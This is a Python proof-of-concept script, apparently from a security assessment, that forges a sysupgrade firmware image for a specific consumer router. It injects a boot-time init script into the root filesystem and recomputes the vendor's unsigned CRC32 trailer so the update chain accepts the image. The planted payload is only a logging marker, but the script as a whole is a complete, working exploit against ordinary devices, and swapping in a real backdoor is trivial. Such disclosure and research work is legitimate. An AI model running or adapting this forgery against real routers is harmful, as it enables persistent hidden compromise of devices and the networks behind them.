#!/usr/bin/env python3
"""B03-16 PoC: forge a firmware image for B-Optix BO-RT622-G31 / EasyWRT 3.3.3.

Takes the vendor sysupgrade image, replaces the squashfs root filesystem by one that carries
an extra boot-time init script (a harmless marker), rebuilds the GNU tar container and appends
the vendor's fwtool metadata block + trailer byte-for-byte unchanged. No key, password or
secret of any kind is needed because the update chain verifies no signature.

usage: python3 -I forge_image.py <vendor.bin> <workdir> <out.bin>
needs unsquashfs / mksquashfs on PATH (conda env iotverify).
"""
import hashlib
import io
import os
import stat
import struct
import subprocess
import sys
import tarfile
from pathlib import Path

vendor, work, out = Path(sys.argv[1]), Path(sys.argv[2]), Path(sys.argv[3])
work.mkdir(parents=True, exist_ok=True)
PREFIX = "sysupgrade-bo-rt622-g31"
TRAILER_MAGIC = bytes.fromhex("465778301a8921bf")

data = vendor.read_bytes()
assert data[-16:-8] == TRAILER_MAGIC, "not an fwtool-style sysupgrade image"
meta_len = struct.unpack(">I", data[-4:])[0]
tail = data[-16 - meta_len:]          # metadata JSON + trailer, reused verbatim
print("vendor image   : %d bytes sha256 %s" % (len(data), hashlib.sha256(data).hexdigest()))
print("fwtool tail    : %d bytes (metadata %d + trailer 16), JSON: %s" % (len(tail), meta_len, tail[:meta_len].decode().strip()))

tf = tarfile.open(fileobj=io.BytesIO(data), mode="r:")
members = {m.name: m for m in tf.getmembers()}
orig = {k: tf.extractfile(members[PREFIX + "/" + k]).read() for k in ("CONTROL", "kernel", "root")}
headers = {k: members[PREFIX + "/" + k] for k in orig}
print("tar members    : " + ", ".join("%s=%d" % (k, len(v)) for k, v in orig.items()))
print("CONTROL        : %r" % orig["CONTROL"])

# 1. unpack the squashfs (device nodes cannot be created unprivileged; only 'dev/console' is one)
sq = work / "sq"
if sq.exists():
    raise SystemExit("workdir %s already has sq/, remove it first" % work)
root_orig = work / "root.orig"
root_orig.write_bytes(orig["root"])
r = subprocess.run(["unsquashfs", "-no-progress", "-processors", "2", "-d", str(sq), str(root_orig)],
                   capture_output=True)
if r.returncode not in (0, 1, 2) or not (sq / "sbin" / "init").exists():
    raise SystemExit("unsquashfs failed rc=%d\n%s" % (r.returncode, r.stderr.decode()))

# 2. attacker payload: a boot-time init script + symlink, plus a line in the login banner
initd = sq / "etc" / "init.d" / "b0316poc"
initd.write_bytes(b"""#!/bin/sh /etc/rc.common
# B03-16 PoC marker: proof-of-concept payload inside a forged firmware image.
START=99
start_service() {
	logger -t b03-16-poc "forged firmware image B03-16 booted: attacker init script executed"
	echo "forged firmware B03-16 booted $(cat /proc/uptime)" >> /etc/b03-16-poc.log
}
""")
os.chmod(initd, 0o755)
os.symlink("../init.d/b0316poc", sq / "etc" / "rc.d" / "S99b0316poc")
with (sq / "etc" / "banner").open("ab") as f:
    f.write(b" * FORGED IMAGE B03-16 (PoC) - this root filesystem was modified by an attacker\n")

# 3. rebuild squashfs with the vendor's layout (4.0, xz, 256 KiB blocks, no xattrs, not exportable)
newroot = work / "root.new"
if newroot.exists():
    newroot.unlink()
r = subprocess.run(["mksquashfs", str(sq), str(newroot), "-comp", "xz", "-b", "262144", "-no-exports", "-no-xattrs",
                    "-all-root", "-noappend", "-no-recovery", "-no-progress", "-processors", "2"], capture_output=True)
if r.returncode != 0:
    raise SystemExit("mksquashfs failed rc=%d\n%s" % (r.returncode, r.stderr.decode()))
new = dict(orig)
new["root"] = newroot.read_bytes()
print("forged root    : %d bytes sha256 %s (vendor root sha256 %s)" % (
    len(new["root"]), hashlib.sha256(new["root"]).hexdigest(), hashlib.sha256(orig["root"]).hexdigest()))

# 4. rebuild the tar container: same member order/names/modes as the vendor image
buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode="w", format=tarfile.GNU_FORMAT) as to:
    d = tarfile.TarInfo(PREFIX + "/")
    d.type, d.mode, d.mtime = tarfile.DIRTYPE, headers["CONTROL"].mode, headers["CONTROL"].mtime
    to.addfile(d)
    for k in ("CONTROL", "kernel", "root"):
        ti = tarfile.TarInfo(PREFIX + "/" + k)
        ti.size, ti.mode, ti.mtime = len(new[k]), headers[k].mode, headers[k].mtime
        to.addfile(ti, io.BytesIO(new[k]))
tar = buf.getvalue()
assert tar[257:265] == b"ustar  \0"
# The vendor /usr/bin/fwtool differs from stock OpenWrt: trailer word 2 (0x1a8921bf in the vendor
# image) is the raw CRC32 register value (init 0xffffffff, no final xor) of everything before the
# 16-byte trailer. It is an unkeyed checksum: recompute it for the modified body.
import zlib
body = tar + tail[:-16]
trailer = data[-16:]
vendor_crc = struct.unpack(">I", trailer[4:8])[0]
assert (zlib.crc32(data[:-16]) ^ 0xFFFFFFFF) == vendor_crc, "vendor CRC rule mismatch"
newcrc = struct.pack(">I", zlib.crc32(body) ^ 0xFFFFFFFF)
forged = body + trailer[:4] + newcrc + trailer[8:]
out.write_bytes(forged)
print("fwtool CRC32   : vendor 0x%08x -> forged 0x%s (bytes at offset 0x%x)" % (
    vendor_crc, newcrc.hex(), len(body) + 4))
print("forged image   : %s %d bytes sha256 %s" % (out, len(forged), hashlib.sha256(forged).hexdigest()))
print("metadata reused verbatim from vendor image:", tail[:meta_len].decode().strip())
